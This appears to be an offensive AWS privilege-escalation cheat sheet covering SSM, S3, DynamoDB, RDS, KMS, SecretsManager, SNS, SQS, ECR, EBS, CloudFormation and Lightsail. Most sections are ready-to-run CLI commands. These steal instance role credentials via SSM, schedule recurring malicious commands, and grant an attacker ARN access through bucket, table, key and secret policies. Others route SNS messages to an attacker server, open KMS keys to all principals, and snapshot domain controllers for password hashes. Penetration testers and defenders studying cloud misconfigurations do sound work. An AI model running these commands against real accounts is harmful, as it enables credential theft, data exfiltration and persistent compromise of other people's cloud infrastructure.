# Privilege Escalation via Other Services

This document covers privilege escalation paths through data services, security services, and infrastructure services, including S3, DynamoDB, RDS, KMS, SecretsManager, SNS, SQS, SSM, ECR, EBS, Lightsail, and others.

## SSM (Systems Manager)

### ssm:SendCommand — Remote Command Execution

**Required permissions**: `ssm:SendCommand`

Execute commands on instances running the SSM Agent to steal instance role credentials.

```bash
# Discover controllable instances
aws ssm describe-instance-information

# Execute command
aws ssm send-command --instance-ids <instance_id> \
  --document-name "AWS-RunShellScript" \
  --parameters 'commands=["curl http://169.254.169.254/latest/meta-data/iam/security-credentials/ && curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role_name>"]'
```

### ssm:StartSession — Interactive Shell

**Required permissions**: `ssm:StartSession`

```bash
aws ssm start-session --target <instance_id>
```

Can also be used to enter ECS containers (requires ExecuteCommand to be enabled):

```bash
aws ssm start-session --target "ecs:<cluster>_<task_id>_<runtime_id>"
```

### ssm:DescribeParameters + ssm:GetParameter — Read Parameter Store

**Required permissions**: `ssm:DescribeParameters`, `ssm:GetParameter`

The Parameter Store often holds sensitive information such as SSH keys, API keys, and database passwords.

```bash
aws ssm describe-parameters
aws ssm get-parameter --name <param_name> --with-decryption
```

### ssm:CreateAssociation — Persistent Command Execution

**Required permissions**: `ssm:CreateAssociation`

Create a State Manager association to automatically execute commands at a fixed interval.

```bash
aws ssm create-association --name AWS-RunShellScript \
  --targets Key=InstanceIds,Values=<instance_id> \
  --parameters 'commands=["<malicious_command>"]' \
  --schedule-expression "rate(30 minutes)"
```

## S3

### s3:PutObject + s3:GetObject — Configuration File Tampering

**Required permissions**: `s3:PutObject`, `s3:GetObject`

Many services store configuration in S3; modifying these files can indirectly lead to privilege escalation:

- **CloudFormation template buckets**: hijack deployments, inject malicious resources
- **EC2 UserData script buckets**: inject malicious code
- **Terraform state files** (`.tfstate`): inject malicious resource definitions to gain RCE
- **CodeBuild buildspec.yml**: modify build commands

```bash
# Download CloudFormation template
aws s3 cp s3://cf-templates-<region>-<account>/template.json ./

# Upload after modification
aws s3 cp ./template.json s3://cf-templates-<region>-<account>/template.json
```

### s3:PutBucketNotification — Deployment Hijacking

Combined with `s3:PutObject` and `s3:GetObject` permissions, use bucket notifications to hijack CloudFormation deployments. Replace the content during the brief window between template upload and deployment.

The Pacu module `cfn__resource_injection` automates this attack.

### s3:PutBucketPolicy — Bucket Policy Modification

**Required permissions**: `s3:PutBucketPolicy` (must be from the same account)

```bash
aws s3api put-bucket-policy --bucket <bucket> --policy '{
  "Version":"2012-10-17",
  "Statement":[{"Effect":"Allow","Principal":{"AWS":"<attacker_arn>"},"Action":"s3:*","Resource":["arn:aws:s3:::<bucket>","arn:aws:s3:::<bucket>/*"]}]
}'
```

### s3:GetBucketAcl + s3:PutBucketAcl — ACL Modification

```bash
aws s3api put-bucket-acl --bucket <bucket> --access-control-policy file://acl.json
```

## DynamoDB

### dynamodb:PutResourcePolicy — Resource Policy Injection

**Required permissions**: `dynamodb:PutResourcePolicy`

DynamoDB has supported resource policies since March 2024. An attacker can grant themselves or an external account full access to a table. Administrators granting `dynamodb:Put*` may inadvertently include this permission.

```bash
aws dynamodb put-resource-policy --resource-arn <table_arn> \
  --policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"AWS":"<attacker_arn>"},"Action":"dynamodb:*","Resource":"<table_arn>"}]}'
```

**Note**: DynamoDB tables may contain AWS credentials or data that can trigger Lambda code injection.

## RDS

### rds:ModifyDBInstance — Reset Database Password

**Required permissions**: `rds:ModifyDBInstance`

```bash
aws rds modify-db-instance --db-instance-identifier <db_id> \
  --master-user-password 'NewP@ss123!' --apply-immediately
```

**Prerequisite**: Network connectivity to the database instance is required (usually only reachable from inside the VPC).

### rds:AddRoleToDBCluster + iam:PassRole — Role Injection

Attach a high-privilege role to an RDS cluster and access AWS resources through database functions (such as the PostgreSQL `aws_s3` extension).

```bash
aws rds add-role-to-db-cluster --db-cluster-identifier <cluster> \
  --role-arn <high_priv_role_arn>
```

### In-Database Privilege Escalation (Aurora PostgreSQL/MySQL)

Once inside the database, use the attached IAM role to access S3 through extensions:

```sql
-- PostgreSQL
SELECT aws_s3.table_import_from_s3('ttemp','','(format text)',
  aws_commons.create_s3_uri('bucket-name','secret-file.txt','us-east-1'));

-- MySQL
LOAD DATA FROM S3 's3://mybucket/data.txt' INTO TABLE ttemp(col);
```

## KMS

### kms:PutKeyPolicy — Key Policy Modification

**Required permissions**: `kms:PutKeyPolicy` (optionally `kms:ListKeys`, `kms:GetKeyPolicy`)

Modify the KMS key policy to grant the attacker full control.

```bash
aws kms put-key-policy --key-id <key_id> --policy-name default \
  --policy '{"Version":"2012-10-17","Statement":[
    {"Effect":"Allow","Principal":{"AWS":"arn:aws:iam::<account>:root"},"Action":"kms:*","Resource":"*"},
    {"Effect":"Allow","Principal":{"AWS":"<attacker_arn>"},"Action":"kms:*","Resource":"*"}
  ]}'
```

### kms:CreateGrant — Key Usage Authorization

**Required permissions**: `kms:CreateGrant`

```bash
aws kms create-grant --key-id <key_id> \
  --grantee-principal <attacker_arn> --operations Decrypt Encrypt
```

**Note**: It may take several minutes for the grant to take effect.

### kms:CreateKey + kms:ReplicateKey — Key Replication Privilege Escalation

Replicate a multi-region KMS key to another region and set a more permissive policy.

```bash
aws kms replicate-key --key-id <mrk_key_id> --replica-region <region> \
  --bypass-policy-lockout-safety-check \
  --policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"AWS":"*"},"Action":"kms:*","Resource":"*"}]}'
```

## SecretsManager

### secretsmanager:GetSecretValue — Read Secrets

**Required permissions**: `secretsmanager:GetSecretValue`

```bash
aws secretsmanager list-secrets
aws secretsmanager get-secret-value --secret-id <secret_name>
```

### secretsmanager:PutResourcePolicy — Resource Policy Modification

Grant an external account access to secrets.

```bash
aws secretsmanager put-resource-policy --secret-id <secret_name> \
  --resource-policy '{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Principal":{"AWS":"<attacker_account_arn>"},"Action":"secretsmanager:GetSecretValue","Resource":"*"}]}'
```

## SNS

### sns:Subscribe — Message Eavesdropping

**Required permissions**: `sns:Subscribe`

Subscribe to an SNS topic to obtain sensitive information.

```bash
aws sns subscribe --topic-arn <topic_arn> --protocol https \
  --endpoint https://<attacker_server>/sns
```

### sns:AddPermission — Grant Unauthorized Access

```bash
aws sns add-permission --topic-arn <topic_arn> --label attacker \
  --aws-account-id <attacker_account> --action-name Publish Subscribe
```
### SNS-Triggered Lambda (No SourceArn Restriction)

When the Lambda resource policy allows `sns.amazonaws.com` to invoke it but does not restrict `SourceArn`, an attacker can create their own SNS topic, subscribe the target Lambda to it, and trigger execution.

```bash
TOPIC=$(aws sns create-topic --name attacker-topic --query TopicArn --output text)
aws sns subscribe --topic-arn $TOPIC --protocol lambda \
  --notification-endpoint <victim_lambda_arn>
aws sns publish --topic-arn $TOPIC --message '<attacker_controlled_input>'
```

## SQS

### sqs:AddPermission — Queue Access Authorization

```bash
aws sqs add-permission --queue-url <url> --label attacker \
  --aws-account-ids <attacker_account> --actions SendMessage ReceiveMessage
```

### sqs:ReceiveMessage — Message Theft

```bash
aws sqs receive-message --queue-url <url>
```

## ECR

### ecr:SetRepositoryPolicy — Repository Policy Modification

Modify the ECR repository policy to allow unauthorized image pulls or pushes.

```bash
aws ecr set-repository-policy --repository-name <repo> \
  --policy-text '{"Version":"2008-10-17","Statement":[{"Effect":"Allow","Principal":"*","Action":["ecr:BatchGetImage","ecr:GetDownloadUrlForLayer"]}]}'
```

### ecr:PutImage — Image Tag Overwrite (Supply Chain Attack)

Overwrite existing tags (such as `stable`, `prod`) with a malicious image, affecting downstream Lambda container functions, ECS services, etc.

### ecr:CreatePullThroughCacheRule — Cache Rule Hijacking

Create a pull-through cache rule that maps an attacker-controlled upstream repository to a trusted private ECR prefix.

```bash
aws ecr create-pull-through-cache-rule --ecr-repository-prefix trusted \
  --upstream-registry-url public.ecr.aws
```

## EBS

### ebs:ListSnapshotBlocks + ebs:GetSnapshotBlock — Snapshot Data Theft

**Required permissions**: `ebs:ListSnapshotBlocks`, `ebs:GetSnapshotBlock`, `ec2:DescribeSnapshots`

Download an EBS snapshot and analyze it locally to extract credentials and passwords (e.g. Active Directory NTDS.dit).

Tool: CloudCopy (automates extraction of password hashes from domain controllers).

### ec2:CreateSnapshot — Domain Controller Snapshot

```bash
aws ec2 create-snapshot --volume-id <dc_volume_id> --description "privesc"
```

## CloudFormation (No PassRole)

### cloudformation:UpdateStack — Abuse an Already-Attached Role

**Required permissions**: `cloudformation:UpdateStack` (or `cloudformation:SetStackPolicy` to obtain it)

No PassRole needed; directly abuse the role attached to an existing Stack.

```bash
aws cloudformation update-stack --stack-name <existing_stack> \
  --template-url https://<bucket>.s3.amazonaws.com/malicious.json \
  --capabilities CAPABILITY_IAM
```

### cloudformation:CreateChangeSet + cloudformation:ExecuteChangeSet

```bash
aws cloudformation create-change-set --stack-name <stack> \
  --change-set-name privesc --change-set-type UPDATE \
  --template-url https://<bucket>.s3.amazonaws.com/template.json \
  --capabilities CAPABILITY_IAM
aws cloudformation execute-change-set --change-set-name privesc --stack-name <stack>
```

## Lightsail

### lightsail:DownloadDefaultKeyPair / GetInstanceAccessDetails

**Note**: Lightsail uses AWS-managed account roles rather than user IAM roles, so it cannot be used for IAM-level privilege escalation. However, it can be used to obtain sensitive information from within instances.

```bash
aws lightsail download-default-key-pair
aws lightsail get-instance-access-details --instance-name <name>
```

### lightsail:GetRelationalDatabaseMasterUserPassword

```bash
aws lightsail get-relational-database-master-user-password \
  --relational-database-name <name>
```

## EventBridge (No PassRole)

### Existing High-Privilege Scheduler Role

If an existing EventBridge Scheduler uses a high-privilege role, `scheduler:UpdateSchedule` can be used to modify the target to execute arbitrary APIs.

## Redshift

### redshift:GetClusterCredentials

Obtain temporary database credentials for a Redshift cluster, which can be used to access sensitive data within the database.

```bash
aws redshift get-cluster-credentials --db-user <user> \
  --cluster-identifier <cluster_id> --database-name <db>
```

## EFS

### elasticfilesystem:PutFileSystemPolicy

Modify the EFS file system policy to grant unauthorized access.

## Route53 / ACM-PCA

### route53:CreateHostedZone + route53:ChangeResourceRecordSets + acm-pca:IssueCertificate

Create a hosted zone, modify DNS records, and use an ACM private CA to issue certificates, which can be used for man-in-the-middle attacks.
